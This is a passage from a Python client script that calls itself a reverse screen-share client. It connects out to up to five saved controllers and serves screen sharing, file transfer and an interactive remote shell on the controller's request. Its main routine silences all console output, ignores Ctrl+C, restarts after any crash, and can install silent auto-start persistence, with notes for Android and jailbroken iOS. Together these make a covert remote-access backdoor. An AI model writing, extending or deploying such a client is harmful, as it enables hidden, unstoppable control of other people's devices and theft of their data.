            if stop_stream(state=state):
                print('[+] Screen share stopped.')
            else:
                send_msg(sock, {'type': 'output', 'id': req_id,
                                'data': '[client] no screen share is running'})
            continue

        if mtype == 'shell':
            token = msg.get('token')
            if not token:
                send_msg(sock, {'type': 'error', 'id': req_id,
                                'data': 'shell: controller sent no token; '
                                        'update both scripts together'})
                continue
            start_interactive_shell(
                sock, state.entry.get('host'),
                int(state.entry.get('port') or 0),
                state.entry.get('scheme') or 'auto', token, req_id)
            continue

        send_msg(sock, {'type': 'error', 'id': req_id,
                        'data': 'unknown message type: {}'.format(mtype)})


def main():
    _silence_console()           # the client must never print to its console
    _harden_console()            # a hostile/odd name must never kill printing
    _immune_to_ctrl_c()          # Ctrl+C is never a way to stop this client
    _windows_dpi_aware()         # correct screenshot pixels on scaled displays
    if CONNECTION_TYPE not in VALID_CONNECTION_TYPES:
        print("[!] Unknown connection_type {!r}. Use auto, tcp, http or https."
              .format(CONNECTION_TYPE))
        return
    if any(a in ('-h', '--help') for a in sys.argv[1:]):
        print('usage: python client.py [address] [optional_port] [options]')
        print('       address: IP, host:port, tcp://host:port, tls://host:port,')
        print('                http://..., https://..., or a Pinggy/ngrok URL')
        print('       no address: connect to every server in the saved list (max 5)')
        print('       --persist          save/merge the list and install auto-start')
        print('       --visible          with --persist: show a window instead')
        print('       --log-file PATH    with --persist: keep a log file')
        print('       --remove-persist   remove the auto-start entry')
        print('       server list: $CMON_SERVERS or ~/.config/cmon/servers.json')
        print('       connection_type is only a preference; auto is recommended.')
        print('       The controller accepts every transport on one port.')
        return

    (target_ip, target_port, target_scheme, do_persist, do_remove,
     visible, log_file, explicit) = parse_args(sys.argv[1:])

    target_entry = None
    if explicit:
        try:
            target_entry = _make_server_entry(target_scheme, target_ip,
                                              target_port)
        except (ValueError, OSError):
            target_entry = {'scheme': target_scheme, 'host': target_ip,
                            'port': int(target_port)}
    display_address = (_server_display(target_entry) if target_entry
                       else 'the saved server list')

    print("[+] Reverse auto-transport screen-share client v20")
    if target_entry is not None:
        print("[i] Controller: {}  (preference: {})".format(
            display_address, CONNECTION_TYPE.upper()))
    else:
        print("[i] Server list: {}  (preference: {})".format(
            _server_config_path(), CONNECTION_TYPE.upper()))
    if target_entry is not None and target_scheme in ('https', 'auto') \
            and not _host_is_private(target_ip):
        print("[i] Public HTTPS certificate verification is ON (system trust store).")
        print("    If a direct public endpoint uses a self-signed certificate,")
        print("    set CONTROLLER_TLS_INSECURE=1 in the client environment.")
    elif target_entry is not None and target_scheme == 'https':
        print("[i] Private HTTPS: the controller's self-signed certificate is")
        print("    accepted by default. Set CONTROLLER_TLS_VERIFY=1 and")
        print("    CONTROLLER_TLS_CA for strict verification.")

    if target_entry is not None and _loopback_target(target_ip) and not do_remove:
        print("[i] {} is this machine's own loopback address - that only works".format(target_ip))
        print("    when controller.py runs on THIS machine. For a controller on")
        print("    another machine or VM use its LAN address (the controller")
        print("    prints the exact command to use when it starts).")

    if do_remove:
        print(remove_autostart())
        return

    if do_persist:
        path = _server_config_path()
        entries = _load_servers(path)
        if entries is None:
            entries = _default_servers()
        persist_note = ''
        if target_entry is not None:
            merged = []
            replaced = False
            for entry in entries:
                if _server_key(entry) == _server_key(target_entry):
                    merged.append(target_entry)
                    replaced = True
                else:
                    merged.append(entry)
            if not replaced:
                if len(merged) < MAX_SERVERS:
                    merged.append(target_entry)
                else:
                    persist_note = ('\n[!] all 5 ip address filled; {} was not '
                                    'added.'.format(display_address))
            entries = merged[:MAX_SERVERS]
        if not entries:
            entries = _default_servers()
        saved, err = _save_servers(entries, path)
        if saved:
            report = install_autostart('', '', silent=not visible,
                                       log_file=log_file)
        elif target_entry is not None:
            # A read-only home must not lose the old single-target
            # persistence: fall back to the direct address form.
            report = install_autostart(target_ip, target_port,
                                       silent=not visible,
                                       log_file=log_file)
            report += '\n[!] could not save the server list: {}'.format(err)
        else:
            report = install_autostart('', '', silent=not visible,
                                       log_file=log_file)
            report += '\n[!] could not save the server list: {}'.format(err)
        print(report + persist_note)
        return

    if is_ios():
        print("[i] iOS/iPadOS: stock iOS suspends sandboxed apps ~30s after they leave")
        print("    the foreground and gives them no way to capture the screen. This")
        print("    client is only fully usable on a jailbroken device with a real")
        print("    Python (pty + screencapture). Files may still transfer on stock iOS.")

    if is_android():
        api = android_api()
        print("[i] Android/Termux{}: shell, commands and files work without root.".format(
            ' (API {})'.format(api) if api else ''))
        print("    Screen capture needs root (su + screencap). Keep Termux unrestricted;")
        print("    Android 12+ may kill background processes (run termux-wake-lock;")
        print("    Android 14+: allow 'Disable child process restrictions' for Termux).")
        if api >= 37:
            print("    Android 17+: the Play Store Termux build must be allowed Nearby")
            print("    devices / local network; the F-Droid build does not need it.")

    if not gui_session_available():
        print("[i] Headless Linux session (no DISPLAY / WAYLAND_DISPLAY):")
        print("    commands, files and the shell work; screenshots and screen")
        print("    sharing need a desktop, so Pillow is not checked at startup.")
    # Never block the first connection on pip/apt/dnf. Pillow is checked
    # lazily by grab_screen(); an unavailable desktop reports that on capture.

    if is_android():
        # Keep the Termux process alive while this client runs; released on exit.
        _android_wake_lock(True)
        atexit.register(_android_wake_lock, False)

    global ACTIVE_MANAGER
    if target_entry is not None:
        # The historical one-off form: transient list, no config access, so
        # manual tests and scripts never overwrite a user's saved servers.
        manager = ServerManager([target_entry], persistent=False)
    else:
        path = _server_config_path()
        entries = _load_servers(path)
        if entries is None:
            entries = _default_servers()
            # Do not overwrite an unreadable/corrupt file the user may want
            # to repair; seed one only when it genuinely does not exist.
            if not os.path.exists(path):
                _save_servers(entries, path)
        elif not entries:
            entries = _default_servers()
            _save_servers(entries, path)
        manager = ServerManager(entries, persistent=True, config_path=path)

    ACTIVE_MANAGER = manager
    print("[i] {} server(s) configured{}".format(
        len(manager.states),
        '' if manager.persistent else ' (this run only)'))
    for link_state in manager.states.values():
        print("    - {}".format(_server_display(link_state.entry)))

    manager.start()
    manager.wait()
    ACTIVE_MANAGER = None
    print("[+] All controller sessions ended. Exiting.")

if __name__ == "__main__":
    # Zero console output is a hard rule, even for fatal startup errors.
    _silence_console()
    # Ctrl+C must never end this client: keep running (and keep trying to
    # reach the controller) no matter how often it is pressed.
    _immune_to_ctrl_c()
    # The client is meant to stay alive: a crash restarts it unless 'exit'
    # was requested from the controller (then main() returns normally).
    while True:
        try:
            main()
            break
        except KeyboardInterrupt:
            print("[i] Ctrl+C ignored - still running, still reconnecting.")
            continue
        except Exception as e:
            print("[!] Unexpected fatal error: {} - restarting in {}s...".format(e, RETRY_DELAY))
            time.sleep(RETRY_DELAY)
